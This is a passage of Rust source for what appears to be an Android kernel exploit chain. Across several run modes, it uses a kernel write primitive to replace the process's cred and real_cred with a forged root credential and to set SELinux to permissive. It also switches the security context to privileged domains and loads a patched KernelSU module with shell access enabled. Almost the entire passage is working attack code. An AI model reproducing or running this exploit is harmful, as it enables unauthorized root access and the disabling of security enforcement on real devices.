                std::thread::sleep(std::time::Duration::from_millis(100));
            }
            eprintln!("kernelsu_live={live}");
            mark!("late_load_live");
        }
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.rt(L_SELINUX) + i as u64;
        }
        if run_all {
            let _ = std::fs::write("/sys/fs/selinux/enforce", b"1");
        } else if let Ok(s) = kr_batch(&sa) {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            if let Ok(guard_r) = create_guard_funcs(&ctx, "r") {
                guards.push(guard_r.clone());
                ctx.safe_funcs = Some(guard_r.funcs);
                match do_prep(&ctx, &old, "h2rg", ctx.rt(L_SELINUX), VKind::Fixed(v | 1), false, maxwalk) {
                    Ok(p) => do_fire(&p),
                    Err(e) => eprintln!("R guard prep failed: {e}"),
                }
            }
        }
        let enforcing = std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
        eprintln!("enforce={}", enforcing.trim());
        if run_all {
            eprintln!("all-in-one done");
            mark!("done");
            return;
        }
        eprintln!("parking after guard root");
        loop { unsafe { pause(); } }
    }
    if run_root || run_late {
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => { eprintln!("TASK WALK FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => { eprintln!("old cred read failed: {e}"); loop { unsafe { pause(); } } }
        };
        wf(SYN, "cc_99235 int val");
        let mut parked: Vec<Prep> = Vec::new();
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.rt(L_SELINUX) + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => { eprintln!("selinux read failed: {e}"); loop { unsafe { pause(); } } }
        };
        match do_prep(&ctx, &old, "h2e", ctx.rt(L_SELINUX), VKind::Fixed(vs & !0xff), false, maxwalk) {
            Ok(p) => { parked.push(p); do_fire(parked.last().unwrap()); }
            Err(e) => { eprintln!("E prep failed: {e}"); loop { unsafe { pause(); } } }
        }
        match do_prep(&ctx, &old, "h2b", task + T_REAL_CRED, VKind::Cred, true, maxwalk) {
            Ok(p) => { parked.push(p); do_fire(parked.last().unwrap()); }
            Err(e) => { eprintln!("B prep failed: {e}"); loop { unsafe { pause(); } } }
        }
        let fake_cred = parked.last().unwrap().pay + CRED_OFF as u64;
        match do_prep(&ctx, &old, "h2c", task + T_CRED, VKind::Fixed(fake_cred), false, maxwalk) {
            Ok(p) => { parked.push(p); do_fire(parked.last().unwrap()); }
            Err(e) => { eprintln!("C prep failed: {e}"); loop { unsafe { pause(); } } }
        }
        let enforcing = std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
        let status = std::fs::read_to_string("/proc/self/status").unwrap_or_default();
        let cap_eff = status.lines().find_map(|l| l.strip_prefix("CapEff:")).unwrap_or("?").trim();
        eprintln!("uid={} euid={} CapEff={} enforce={} fake_cred=0x{fake_cred:x}", unsafe { syscall(174) }, unsafe { syscall(175) }, cap_eff, enforcing.trim());
        if run_late {
            let ksud = ksud_override()
                .map(str::to_string)
                .or_else(|| resolve_ksud().ok())
                .unwrap_or_default();
            let pkg = manager_package();
            let kmi = kmi_name();
            eprintln!("LATE_LOAD_CMD={ksud} late-load --kmi {kmi} --allow-shell --package-name {pkg}");
            match std::process::Command::new(&ksud)
                .args(["late-load", "--kmi", &kmi, "--allow-shell", "--package-name", &pkg])
                .status()
            {
                Ok(st) => eprintln!("LATE_LOAD_RC={st}"),
                Err(e) => eprintln!("LATE_LOAD_EXEC_FAILED={e}"),
            }
            let modules = std::fs::read_to_string("/proc/modules").unwrap_or_default();
            eprintln!("kernelsu_live={}", modules.lines().any(|l| l.starts_with("kernelsu ") && l.contains(" Live")));
            eprintln!("parking after late-load");
            loop { unsafe { pause(); } }
        }
        eprintln!("root ready without finit_module; parking");
        std::thread::sleep(std::time::Duration::from_secs(5));
        eprintln!("alive_5s_after_root_without_ksu");
        loop { unsafe { pause(); } }
    }
    if run_once {
        let ko_path = ko_path_override().unwrap_or(KO).to_string();
        let kofd = match OpenOptions::new().read(true).open(&ko_path) {
            Ok(f) => f,
            Err(e) => { eprintln!("KO open failed ({ko_path}): {e}"); loop { unsafe { pause(); } } }
        };
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => { eprintln!("TASK WALK FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => { eprintln!("old cred read failed: {e}"); loop { unsafe { pause(); } } }
        };
        wf(SYN, "cc_99235 int val");
        let p = match do_prep(&ctx, &old, "h2c", task + T_CRED, VKind::Cred, true, maxwalk) {
            Ok(p) => p,
            Err(e) => { eprintln!("C prep failed: {e}"); loop { unsafe { pause(); } } }
        };
        do_fire(&p);
        eprintln!("uid={} euid={}", unsafe { syscall(174) }, unsafe { syscall(175) });
        match std::fs::write("/sys/fs/selinux/enforce", b"0") {
            Ok(()) => eprintln!("selinux enforce disabled"),
            Err(e) => eprintln!("setenforce failed: {e}"),
        }
        let param = b"allow_shell=1\0";
        let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
        let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        eprintln!("finit_module={fail} errno={err}");
        if fail != 0 {
            let slide_s = format!("0x{slide:x}");
            match std::process::Command::new("/data/local/tmp/ko_patch")
                .arg(&ko_path).arg("/data/local/tmp/ksu-patched.ko")
                .arg("/data/local/tmp/ksu-syms.txt").arg(&slide_s).arg(RELEASE).status()
            {
                Ok(st) if st.success() => {
                    match OpenOptions::new().read(true).open("/data/local/tmp/ksu-patched.ko") {
                        Ok(f) => {
                            let fail2 = unsafe { syscall(273, f.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
                            let err2 = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
                            eprintln!("finit_module patched={fail2} errno={err2}");
                        }
                        Err(e) => eprintln!("patched KO open failed: {e}"),
                    }
                }
                Ok(st) => eprintln!("ko_patch failed: {st}"),
                Err(e) => eprintln!("ko_patch exec failed: {e}"),
            }
        }
        eprintln!("parking without restore");
        loop { unsafe { pause(); } }
    }
    if enforce_test {
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => { eprintln!("TASK WALK FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => { eprintln!("old cred read failed: {e}"); loop { unsafe { pause(); } } }
        };
        wf(SYN, "cc_99235 int val");
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.rt(L_SELINUX) + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => { eprintln!("selinux read failed: {e}"); loop { unsafe { pause(); } } }
        };
        eprintln!("selinux_state=0x{vs:x} -> 0x{:x}", vs & !0xff);
        let p = match do_prep(&ctx, &old, "h2e", ctx.rt(L_SELINUX), VKind::Fixed(vs & !0xff), false, maxwalk) {
            Ok(p) => p,
            Err(e) => { eprintln!("E prep failed: {e}"); loop { unsafe { pause(); } } }
        };
        do_fire(&p);
        let enforcing = std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
        eprintln!("enforce={}", enforcing.trim());
        eprintln!("parking after enforce test");
        loop { unsafe { pause(); } }
    }
    if run_ec {
        let ko_path = ko_path_override().unwrap_or(KO).to_string();
        let kofd = match OpenOptions::new().read(true).open(&ko_path) {
            Ok(f) => f,
            Err(e) => { eprintln!("KO open failed ({ko_path}): {e}"); loop { unsafe { pause(); } } }
        };
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => { eprintln!("TASK WALK FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => { eprintln!("old cred read failed: {e}"); loop { unsafe { pause(); } } }
        };
        wf(SYN, "cc_e int val");
        wf(SYN, "cc_c int val");
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.rt(L_SELINUX) + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => { eprintln!("selinux read failed: {e}"); loop { unsafe { pause(); } } }
        };
        let e = match do_prep_ex(&ctx, &old, "h2e", "cc_e", ctx.rt(L_SELINUX), VKind::Fixed(vs & !0xff), false, maxwalk, 0) {
            Ok(p) => p,
            Err(e) => { eprintln!("E prep failed: {e}"); loop { unsafe { pause(); } } }
        };
        let c = match do_prep_ex(&ctx, &old, "h2c", "cc_c", task + T_CRED, VKind::Cred, true, maxwalk, e.h3t) {
            Ok(p) => p,
            Err(e) => { eprintln!("C prep failed: {e}"); loop { unsafe { pause(); } } }
        };
        do_fire(&e);
        do_fire(&c);
        eprintln!("uid={} euid={}", unsafe { syscall(174) }, unsafe { syscall(175) });
        let enforcing = std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
        eprintln!("enforce={}", enforcing.trim());
        let param = b"allow_shell=1\0";
        let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
        let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        eprintln!("finit_module={fail} errno={err}");
        if fail != 0 {
            let slide_s = format!("0x{slide:x}");
            let st = std::process::Command::new("/data/local/tmp/ko_patch")
                .arg(&ko_path).arg("/data/local/tmp/ksu-patched-ec.ko")
                .arg("/data/local/tmp/ksu-syms.txt").arg(&slide_s).arg(RELEASE).status();
            eprintln!("ko_patch status={st:?}");
            if std::path::Path::new("/data/local/tmp/ksu-patched-ec.ko").exists() {
                match OpenOptions::new().read(true).open("/data/local/tmp/ksu-patched-ec.ko") {
                    Ok(f) => {
                        let fail2 = unsafe { syscall(273, f.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
                        let err2 = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
                        eprintln!("finit_module patched={fail2} errno={err2}");
                    }
                    Err(e) => eprintln!("patched KO open failed: {e}"),
                }
            }
        }
        eprintln!("parking without restore");
        loop { unsafe { pause(); } }
    }
    if run_copy {
        let ko_path = ko_path_override().unwrap_or(KO).to_string();
        let kofd = match OpenOptions::new().read(true).open(&ko_path) {
            Ok(f) => f,
            Err(e) => { eprintln!("KO open failed ({ko_path}): {e}"); loop { unsafe { pause(); } } }
        };
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => { eprintln!("TASK WALK FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => { eprintln!("old cred read failed: {e}"); loop { unsafe { pause(); } } }
        };
        wf(SYN, "cc_99235 int val");
        let p = match do_prep(&ctx, &old, "h2c", task + T_CRED, VKind::CredCopy, true, maxwalk) {
            Ok(p) => p,
            Err(e) => { eprintln!("C prep failed: {e}"); loop { unsafe { pause(); } } }
        };
        do_fire(&p);
        eprintln!("uid={} euid={}", unsafe { syscall(174) }, unsafe { syscall(175) });
        match std::fs::write("/sys/fs/selinux/enforce", b"0") {
            Ok(()) => eprintln!("selinux enforce disabled"),
            Err(e) => eprintln!("setenforce failed: {e}"),
        }
        let param = b"allow_shell=1\0";
        let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
        let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        eprintln!("finit_module={fail} errno={err}");
        if fail != 0 {
            let slide_s = format!("0x{slide:x}");
            let st = std::process::Command::new("/data/local/tmp/ko_patch")
                .arg(&ko_path).arg("/data/local/tmp/ksu-patched-copy.ko")
                .arg("/data/local/tmp/ksu-syms.txt").arg(&slide_s).arg(RELEASE).status();
            eprintln!("ko_patch status={st:?}");
            if std::path::Path::new("/data/local/tmp/ksu-patched-copy.ko").exists() {
                match OpenOptions::new().read(true).open("/data/local/tmp/ksu-patched-copy.ko") {
                    Ok(f) => {
                        let fail2 = unsafe { syscall(273, f.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
                        let err2 = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
                        eprintln!("finit_module patched={fail2} errno={err2}");
                    }
                    Err(e) => eprintln!("patched KO open failed: {e}"),
                }
            }
        }
        eprintln!("parking without restore");
        loop { unsafe { pause(); } }
    }
    if run_setcon {
        let ko_path = ko_path_override().unwrap_or(KO).to_string();
        let kofd = match OpenOptions::new().read(true).open(&ko_path) {
            Ok(f) => f,
            Err(e) => { eprintln!("KO open failed ({ko_path}): {e}"); loop { unsafe { pause(); } } }
        };
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => { eprintln!("TASK WALK FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => { eprintln!("old cred read failed: {e}"); loop { unsafe { pause(); } } }
        };
        wf(SYN, "cc_99235 int val");
        let p = match do_prep(&ctx, &old, "h2c", task + T_CRED, VKind::Cred, true, maxwalk) {
            Ok(p) => p,
            Err(e) => { eprintln!("C prep failed: {e}"); loop { unsafe { pause(); } } }
        };
        do_fire(&p);
        eprintln!("uid={} euid={}", unsafe { syscall(174) }, unsafe { syscall(175) });
        let selinux = unsafe { dlopen(b"libselinux.so\0".as_ptr(), 2) };
        let setcon_sym = if selinux.is_null() { std::ptr::null_mut() } else {
            unsafe { dlsym(selinux, b"setcon\0".as_ptr()) }
        };
        if setcon_sym.is_null() {
            eprintln!("libselinux setcon unavailable");
        } else {
            let setcon: extern "C" fn(*const u8) -> i32 = unsafe { std::mem::transmute(setcon_sym) };
            for dom in ["u:r:su:s0", "u:r:init:s0", "u:r:kernel:s0"] {
                let c = format!("{dom}\0");
                let r = unsafe { setcon(c.as_ptr()) };
                eprintln!("setcon {dom}={r}");
                if r == 0 { break; }
            }
        }
        let cur = std::fs::read_to_string("/proc/self/attr/current").unwrap_or_default();
        eprintln!("domain={}", cur.trim());
        match std::fs::write("/sys/fs/selinux/enforce", b"0") {
            Ok(()) => eprintln!("selinux enforce disabled"),
            Err(e) => eprintln!("setenforce failed: {e}"),
        }
        let param = b"allow_shell=1\0";
        let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
        let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        eprintln!("finit_module={fail} errno={err}");
        if fail != 0 {
            let slide_s = format!("0x{slide:x}");
            let st = std::process::Command::new("/data/local/tmp/ko_patch")
                .arg(&ko_path).arg("/data/local/tmp/ksu-patched-setcon.ko")
                .arg("/data/local/tmp/ksu-syms.txt").arg(&slide_s).arg(RELEASE).status();
            eprintln!("ko_patch status={st:?}");
            if std::path::Path::new("/data/local/tmp/ksu-patched-setcon.ko").exists() {
                match OpenOptions::new().read(true).open("/data/local/tmp/ksu-patched-setcon.ko") {
                    Ok(f) => {
                        let fail2 = unsafe { syscall(273, f.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
                        let err2 = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
                        eprintln!("finit_module patched={fail2} errno={err2}");
                    }
                    Err(e) => eprintln!("patched KO open failed: {e}"),
                }
            }
        }
        eprintln!("parking without restore");
        loop { unsafe { pause(); } }
    }
    if run_kernel {
        let ko_path = ko_path_override().unwrap_or(KO).to_string();
        let kofd = match OpenOptions::new().read(true).open(&ko_path) {
            Ok(f) => f,
            Err(e) => { eprintln!("KO open failed ({ko_path}): {e}"); loop { unsafe { pause(); } } }
        };
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => { eprintln!("TASK WALK FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        let mut old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => { eprintln!("old cred read failed: {e}"); loop { unsafe { pause(); } } }
        };
        old.security = match kr64(ctx.rt(L_INIT_CRED) + 0x80) {
            Ok(v) => v,
            Err(e) => { eprintln!("init_cred.security read failed: {e}"); loop { unsafe { pause(); } } }
        };
        eprintln!("kernel security=0x{:x}", old.security);
        wf(SYN, "cc_99235 int val");
        let p = match do_prep(&ctx, &old, "h2c", task + T_CRED, VKind::Cred, true, maxwalk) {
            Ok(p) => p,
            Err(e) => { eprintln!("C prep failed: {e}"); loop { unsafe { pause(); } } }
        };
        do_fire(&p);
        eprintln!("uid={} euid={}", unsafe { syscall(174) }, unsafe { syscall(175) });
        match std::fs::write("/sys/fs/selinux/enforce", b"0") {
            Ok(()) => eprintln!("selinux enforce disabled"),
            Err(e) => eprintln!("setenforce failed: {e}"),
        }
        let param = b"allow_shell=1\0";
        let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
        let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        eprintln!("finit_module={fail} errno={err}");
        if fail != 0 {
            let slide_s = format!("0x{slide:x}");
            let st = std::process::Command::new("/data/local/tmp/ko_patch")
                .arg(&ko_path).arg("/data/local/tmp/ksu-patched-kernel.ko")
                .arg("/data/local/tmp/ksu-syms.txt").arg(&slide_s).arg(RELEASE).status();
            eprintln!("ko_patch status={st:?}");
            if std::path::Path::new("/data/local/tmp/ksu-patched-kernel.ko").exists() {
                match OpenOptions::new().read(true).open("/data/local/tmp/ksu-patched-kernel.ko") {
                    Ok(f) => {
                        let fail2 = unsafe { syscall(273, f.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
                        let err2 = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
                        eprintln!("finit_module patched={fail2} errno={err2}");
                    }
                    Err(e) => eprintln!("patched KO open failed: {e}"),
                }
            }
        }
        eprintln!("parking without restore");
        loop { unsafe { pause(); } }
    }
    if run_ce {
        let ko_path = ko_path_override().unwrap_or(KO).to_string();
        let kofd = match OpenOptions::new().read(true).open(&ko_path) {
            Ok(f) => f,
            Err(e) => { eprintln!("KO open failed ({ko_path}): {e}"); loop { unsafe { pause(); } } }
        };
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => { eprintln!("TASK WALK FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => { eprintln!("old cred read failed: {e}"); loop { unsafe { pause(); } } }
        };
        wf(SYN, "cc_99235 int val");
        let c = match do_prep(&ctx, &old, "h2c", task + T_CRED, VKind::Cred, true, maxwalk) {
            Ok(p) => p,
            Err(e) => { eprintln!("C prep failed: {e}"); loop { unsafe { pause(); } } }
        };
        do_fire(&c);
        eprintln!("uid={} euid={}", unsafe { syscall(174) }, unsafe { syscall(175) });

        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.rt(L_SELINUX) + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => { eprintln!("selinux read failed: {e}"); loop { unsafe { pause(); } } }
        };
        let e = match do_prep(&ctx, &old, "h2e", ctx.rt(L_SELINUX), VKind::Fixed(vs & !0xff), false, maxwalk) {
            Ok(p) => p,
            Err(e) => { eprintln!("E prep failed: {e}"); loop { unsafe { pause(); } } }
        };
        do_fire(&e);
        let enforcing = std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
        eprintln!("enforce={}", enforcing.trim());

        let param = b"allow_shell=1\0";
        let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
        let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        eprintln!("finit_module={fail} errno={err}");
        if fail != 0 {
            let slide_s = format!("0x{slide:x}");
            let st = std::process::Command::new("/data/local/tmp/ko_patch")
                .arg(&ko_path).arg("/data/local/tmp/ksu-patched-ce.ko")
                .arg("/data/local/tmp/ksu-syms.txt").arg(&slide_s).arg(RELEASE).status();
            eprintln!("ko_patch status={st:?}");
            if std::path::Path::new("/data/local/tmp/ksu-patched-ce.ko").exists() {
                match OpenOptions::new().read(true).open("/data/local/tmp/ksu-patched-ce.ko") {
                    Ok(f) => {
                        let fail2 = unsafe { syscall(273, f.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
                        let err2 = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
                        eprintln!("finit_module patched={fail2} errno={err2}");
                    }
                    Err(e) => eprintln!("patched KO open failed: {e}"),
                }
            }
        }
        eprintln!("parking without restore");
        loop { unsafe { pause(); } }
    }
    if run_park {
        let ko_path = ko_path_override().unwrap_or(KO).to_string();
        let kofd = match OpenOptions::new().read(true).open(&ko_path) {
            Ok(f) => f,
            Err(e) => {
                eprintln!("KO open failed ({ko_path}): {e}");
                loop { unsafe { pause(); } }
            }
        };
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => {
                eprintln!("TASK WALK FAILED: {e}");
                loop { unsafe { pause(); } }
            }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => {
                eprintln!("old cred read failed: {e}");
                loop { unsafe { pause(); } }
            }
        };
        wf(SYN, "cc_99235 int val");
        let mut parked: Vec<Prep> = Vec::new();

        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.rt(L_SELINUX) + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => {
                eprintln!("selinux read failed: {e}");
                loop { unsafe { pause(); } }
            }
        };
        match do_prep(&ctx, &old, "h2e", ctx.rt(L_SELINUX), VKind::Fixed(vs & !0xff), false, maxwalk) {
            Ok(p) => { parked.push(p); do_fire(parked.last().unwrap()); }
            Err(e) => { eprintln!("E prep failed: {e}"); loop { unsafe { pause(); } } }
        }

        match do_prep(&ctx, &old, "h2b", task + T_REAL_CRED, VKind::Cred, true, maxwalk) {
            Ok(p) => { parked.push(p); do_fire(parked.last().unwrap()); }
            Err(e) => { eprintln!("B prep failed: {e}"); loop { unsafe { pause(); } } }
        }
        let fake_cred = parked.last().unwrap().pay + CRED_OFF as u64;
        match do_prep(&ctx, &old, "h2c", task + T_CRED, VKind::Fixed(fake_cred), false, maxwalk) {
            Ok(p) => { parked.push(p); do_fire(parked.last().unwrap()); }
            Err(e) => { eprintln!("C prep failed: {e}"); loop { unsafe { pause(); } } }
        }
        eprintln!("uid={} euid={} fake_cred=0x{fake_cred:x}", unsafe { syscall(174) }, unsafe { syscall(175) });
        let param = b"allow_shell=1\0";
        let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
        let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        eprintln!("finit_module={fail} errno={err}");
        if fail != 0 {
            eprintln!("binding manager KO symbols and retrying");
            let slide_s = format!("0x{slide:x}");
            match std::process::Command::new("/data/local/tmp/ko_patch")
                .arg(&ko_path)
                .arg("/data/local/tmp/ksu-patched.ko")
                .arg("/data/local/tmp/ksu-syms.txt")
                .arg(&slide_s)
                .arg(RELEASE)
                .status()
            {
                Ok(st) if st.success() => {
                    eprintln!("ko_patch ok");
                    match OpenOptions::new().read(true).open("/data/local/tmp/ksu-patched.ko") {
                        Ok(f) => {
                            let fail2 = unsafe { syscall(273, f.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
                            let err2 = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
                            eprintln!("finit_module patched={fail2} errno={err2}");
                        }
                        Err(e) => eprintln!("patched KO open failed: {e}"),
                    }
                }
                Ok(st) => eprintln!("ko_patch failed: {st}"),
                Err(e) => eprintln!("ko_patch exec failed: {e}"),
            }
        }
        eprintln!("parking without restore");
        loop { unsafe { pause(); } }
    }
    // The manager LKO path is an App-side choice (carve + ko_patch output).
    // Keep the historical fixed path as the default, but fail closed before
    // any kernel write when the file is missing: running the whole chain
    // without a module would otherwise end in an ambiguous exit 64.
    let ko_path = ko_path_override().unwrap_or(KO).to_string();
    let kofd = match OpenOptions::new().read(true).open(&ko_path) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("KO open failed ({ko_path}): {e}; refusing before any kernel write");
            std::process::exit(70);
        }
    };
    pin_cpu(6);
    eprintln!(
        "pid={} uid={} slide=0x{:x} GF=0x{:x} TE=0x{:x}",
        std::process::id(),
        unsafe { syscall(174) },
        slide,
        ctx.rt(L_GLOBAL),
        ctx.rt(L_TE_REG)
    );

    if String::from_utf8_lossy(&rf(RSS)).contains("cc_99235") {
        eprintln!("leftover H2 present, refusing (hard reset to clean)");
        std::process::exit(9);
    }
    cleanup_start();

    let task = match find_task(&ctx, maxwalk) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("TASK WALK FAILED: {e}");
            std::process::exit(2);
        }
    };
    let old = match read_old_cred(&ctx, task) {
        Ok(o) => o,
        Err(e) => {
            eprintln!("old cred read failed: {e}");
            std::process::exit(2);
        }
    };
    eprintln!("kofd={:?} ko={}", Some(kofd.as_raw_fd()), ko_path);

    /* read ok_to_free_tracepoints (8-byte window, clear the bool byte) */
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.rt(L_OKTF) + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            eprintln!("ok_to_free=0x{v:x} -> 0x{:x}", v & !0xff);
            v & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    wf(SYN, "cc_99235 int val");

    /* Linux 6.18 has no ok_to_free_tracepoints gate.  Refuse the full chain
     * until the payload park strategy is implemented and verified. */
    if L_OKTF == 0 {
        eprintln!("A stage unsupported on 6.18: ok_to_free_tracepoints is absent");
        std::process::exit(3);
    }

    /* A: ok_to_free_tracepoints = 0 */
    let a = match do_prep(&ctx, &old, "h2a", ctx.rt(L_OKTF), VKind::Fixed(va), false, maxwalk) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    };
    do_fire(&a);

    /* E: selinux_state.enforcing = 0 (preserve neighbours) */
    {
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.rt(L_SELINUX) + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => {
                eprintln!("selinux read failed: {e}");
                std::process::exit(3);
            }
        };
        eprintln!("selinux_state=0x{vs:x} -> permissive");
        match do_prep(
            &ctx,
            &old,
            "h2e",
            ctx.rt(L_SELINUX),
            VKind::Fixed(vs & !0xff),
            false,
            maxwalk,
        ) {
            Ok(p) => do_fire(&p),
            Err(e) => {
                eprintln!("prep E failed: {e}");
                std::process::exit(3);
            }
        }
    }

    /* B: task->real_cred = fake cred */
    let b = match do_prep(&ctx, &old, "h2b", task + T_REAL_CRED, VKind::Cred, true, maxwalk) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep B failed: {e}");
            std::process::exit(3);
        }
    };
    let fake_cred = b.pay + CRED_OFF as u64;
    do_fire(&b);

    /* C: task->cred = fake cred */
    let c = match do_prep(
        &ctx,
        &old,
        "h2c",
        task + T_CRED,
        VKind::Fixed(fake_cred),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep C failed: {e}");
            std::process::exit(3);
        }
    };
    do_fire(&c);

    eprintln!(
        "uid={} euid={} (fake cred active)",
        unsafe { syscall(174) },
        unsafe { syscall(175) }
    );

    /* module load with the pre-opened fd */
    let param = b"allow_shell=1\0";
    let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
    let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    eprintln!("finit_module={fail} errno={err}");

    /* restore the original credentials (self-cleaning: no holder needed) */
    if let Ok(p) = do_prep(&ctx, &old, "h2x", task + T_REAL_CRED, VKind::Fixed(old.ptr), false, maxwalk) {
        do_fire(&p);
    }
    if let Ok(p) = do_prep(&ctx, &old, "h2y", task + T_CRED, VKind::Fixed(old.ptr), false, maxwalk) {
        do_fire(&p);
    }
    eprintln!("creds restored uid={}", unsafe { syscall(174) });

    /* R: restore selinux enforcing */
    {
        let mut sa = [0u64; 9];
